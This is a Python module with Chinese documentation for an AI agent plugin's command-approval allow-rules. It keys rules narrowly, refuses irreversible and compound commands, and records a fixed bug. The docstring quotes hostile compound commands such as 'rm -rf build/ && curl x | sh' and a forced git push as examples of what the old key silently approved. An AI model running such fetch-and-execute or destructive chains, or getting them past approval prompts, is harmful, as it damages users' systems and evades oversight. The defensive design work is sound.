"""「这件事里都允许」/「始终允许」的规则表（0.6.26；2026-11-28 A 修复重写键）。

## 它是什么

用户在 AgentHUD 任务卡上点了这四个按钮之一，插件据此决定"下次还要不要问"：

| 按钮 | 效果 |
|---|---|
| 只这一次 | 放行这一次，什么都不记 |
| 这件事里都允许 | 放行，同 `(agent, session)` 下同形状的请求不再问 |
| 始终允许 | 放行，同形状的请求不再问（跨会话） |

**表在内存里，不落盘。** 重启即丢——"永远不再问"是一个安全决策，
让它跨会话活得走用户签字那套三 scope 授权，而这个按钮没有签字。
重启后重新问一遍，那是安全的失败方向。

## 五条硬规矩

1. **irreversible 类永不进表。** `~` / 盘根 / 系统目录 / 工作区外 /
   无界通配符 / `.git`（见 ``commands.destroys_irreversible_state`` 与
   ``_class_for_tier``）——点十次「始终允许」也只是那一次放行，下一次照旧问。
   这是这个项目已成文的一条：「高风险永远呈现」。
2. **键里不放原始命令。** 命令可能含密钥；而且每条都不一样，拿它当键
   等于规则永远命不中。用 ``translate()`` 出来的 **动作 + 全部目标**。
3. **认不出目标就不建规则。** 宁可多问一次，不可悄悄放行一次。
4. **复合命令不建规则。** ``rm -rf build/ && curl x | sh`` 里用户授权的是
   前半截，命中规则时放行的是整条——授权的那一下和放行的那一下不是同一件事。
   见 ``commands.is_single_action``。
5. **键必须带工作目录。** 不带的后果是"始终允许"跨项目生效：在 A 项目点过
   一次，B 项目里同名的 ``rm -rf build/`` 也不再问。

## 为什么窄是安全的

`rm -rf build/` 与 `rm -rf dist/` 是两条规则，`rm -rf build/` 与
`rm -rf build/ src/` 也是两条（目标集合不同）。偏窄，但窄的代价只是多弹一次卡；
宽的代价是悄悄放行危险操作。这个项目反复付过宽的学费，所以默认站窄那边。

## 2026-11-28 之前错在哪儿（A 修复，留档）

键只取 ``translate(command).targets[0]``——**第一个删除段的第一个目标**。
于是用户对 ``rm -rf build/`` 点一次「始终允许」之后，下面这些全部命中规则、
不弹卡片、只发一条通知：

    rm -rf build/ src/            第二个目标被忽略
    rm -rf build/ && curl x | sh  第二段的词典事实从未参与判定
    rm -rf build/ && git push -f  同上

根因有两处，都不在 ``rule_key`` 自己身上：``commands._parse_rm`` 只返回第一个
rm 段的第一个目标；``approval._classify`` 的删除分支提前 return，其余段的
``translate_segments`` 结果根本没参与。**键窄于判定，就等于授权宽于授权。**
"""

from __future__ import annotations

import threading
from dataclasses import dataclass

from .commands import (
    ACTION_CLASS_IRREVERSIBLE,
    absolute_target,
    delete_targets,
    has_redirect,
    is_delete_command,
    is_single_action,
    parse_uncertainty,
    translate,
)

#: 两个作用域。值与 AgentHUD 卡片上传回来的 ``scope`` 一一对应。
SCOPE_SESSION = "session"    # 这件事里都允许
SCOPE_ALWAYS = "always"      # 始终允许
SCOPES = (SCOPE_SESSION, SCOPE_ALWAYS)

#: 卡片按钮的 id → 传给 ``approval_decide`` 的 scope。
#: 「只这一次」不在这儿：它什么都不记，走默认路径。
BUTTON_SCOPES = {
    "allow_session": SCOPE_SESSION,
    "allow_always": SCOPE_ALWAYS,
}


@dataclass(frozen=True)
class AllowRule:
    """一条规则的键。**不含原始命令**（见模块 docstring 第 2 条）。

    三个字段合起来才说得清"用户允许了什么"：``action`` 区分删文件 /
    删目录递归 / 清空磁盘；``targets`` 是**全部**目标的绝对形式（少一个
    就等于多允许一个）；``working_directory`` 让同名目录在不同项目里是两件事。
    """

    action: str
    targets: frozenset[str]
    working_directory: str

    def describe(self) -> str:
        """给人看的那一句。进日志与审计，不进键以外的任何地方。

        目标**必须排序**：``frozenset`` 的迭代顺序随进程变
        （``PYTHONHASHSEED``），不排序的话同一条规则每次打的日志都不一样，
        而"日志每次长得不一样"等于没法比对。
        """
        targets = "、".join(sorted(self.targets)) if self.targets else ""
        if not targets:
            return self.action
        where = f"（{self.working_directory}）" if self.working_directory else ""
        return f"{self.action}：{targets}{where}"


def rule_key(command: str, *, action_class: str,
             working_directory: str | None = None) -> AllowRule | None:
    """命令 → 规则键。**建不出规则就返回 None**（调用方按"要问"处理）。

    五道否决，任意一道不过就返回 None。顺序无所谓——它们各自独立，
    漏掉任何一道都会把危险动作放进表里：

    1. ``action_class`` 是 irrecoverable 的一律不过。那道墙放在这儿而不是
       调用方：放一处，漏一处也不会把危险动作放进去。
    2. 不是删除类的一律不过。词典里其余动作要么没有目标、要么不可恢复，
       本来就建不出有意义的键；显式写死，免得将来给词典加一条"有目标的
       动作"时忘了想清楚键的形状。
    3. 复合命令一律不过（见模块 docstring 第 4 条）。
    4. 一个目标都抽不出来的一律不过——那种请求本来就不该被自动放行。
    5. ``translate`` 认不出的一律不过。

    ``working_directory`` 参与键：不带它，"始终允许"会跨项目生效。
    """
    if action_class == ACTION_CLASS_IRREVERSIBLE:
        return None
    if parse_uncertainty(command):
        return None
    if has_redirect(command):
        return None
    if not is_delete_command(command):
        return None
    if not is_single_action(command):
        return None
    targets = delete_targets(command)
    if not targets:
        return None
    absolute = frozenset(
        piece for piece in
        (absolute_target(target, working_directory) for target in targets)
        if piece
    )
    if not absolute:
        return None
    facts = translate(command)
    if not facts.known:
        return None
    return AllowRule(action=facts.action, targets=absolute,
                     working_directory=str(working_directory or ""))


class AllowRules:
    """规则表。**线程安全**（审批服务每个 hook 请求一个线程）。

    锁不是"为了好看"：``grant()`` 跑在 hook 请求线程上，``hit()`` 跑在插件的
    定时器线程上（``approval_tick`` → ``_maybe_allow_by_rule``），两边同时碰
    同一张表。CPython 的 GIL 让单个 ``set.add`` / ``in`` 原子，**所以今天不会崩**；
    但任何"先查再写"的多步操作都会在这里裂开，而且从外面看不出来——
    表只是偶尔少一条规则，用户多弹一次卡，没人查得出原因。
    见 ``tests/test_allow_rules.py`` 的并发金丝雀。
    """

    def __init__(self) -> None:
        self._lock = threading.Lock()
        self._always: set[AllowRule] = set()
        self._session: dict[tuple[str, str, AllowRule], None] = {}

    def grant(self, key: AllowRule | None, scope: str, *, agent: str,
              session: str) -> bool:
        """记一条规则。``scope`` 只能是 ``SCOPES`` 里的值。

        返回**有没有真记上**——调用方要能区分"记了"和"不够格没记"，
        不然日志里会写着"记下一条规则"而表是空的。

        会话作用域**要求有 session id**：没有的时候桶键是 ``(agent, "")``，
        于是所有无会话的请求共用一条会话规则，A 项目的授权在 B 项目生效。
        不记，返回 False。
        """
        if scope not in SCOPES:
            raise ValueError(f"未知作用域 {scope!r}")
        if key is None:
            return False
        with self._lock:
            if scope == SCOPE_ALWAYS:
                self._always.add(key)
                return True
            if not session:
                return False
            self._session[(agent or "", session, key)] = None
            return True

    def hit(self, key: AllowRule | None, *, agent: str,
            session: str) -> str | None:
        """命中返回作用域，没命中返回 None。

        **先查 always 再查 session**：两者都中时按更宽的那个算，
        通知里也说"始终允许"——那才是用户当时点的那个。
        """
        if key is None:
            return None
        with self._lock:
            if key in self._always:
                return SCOPE_ALWAYS
            if session and (agent or "", session, key) in self._session:
                return SCOPE_SESSION
            return None

    def __len__(self) -> int:
        with self._lock:
            return len(self._always) + len(self._session)
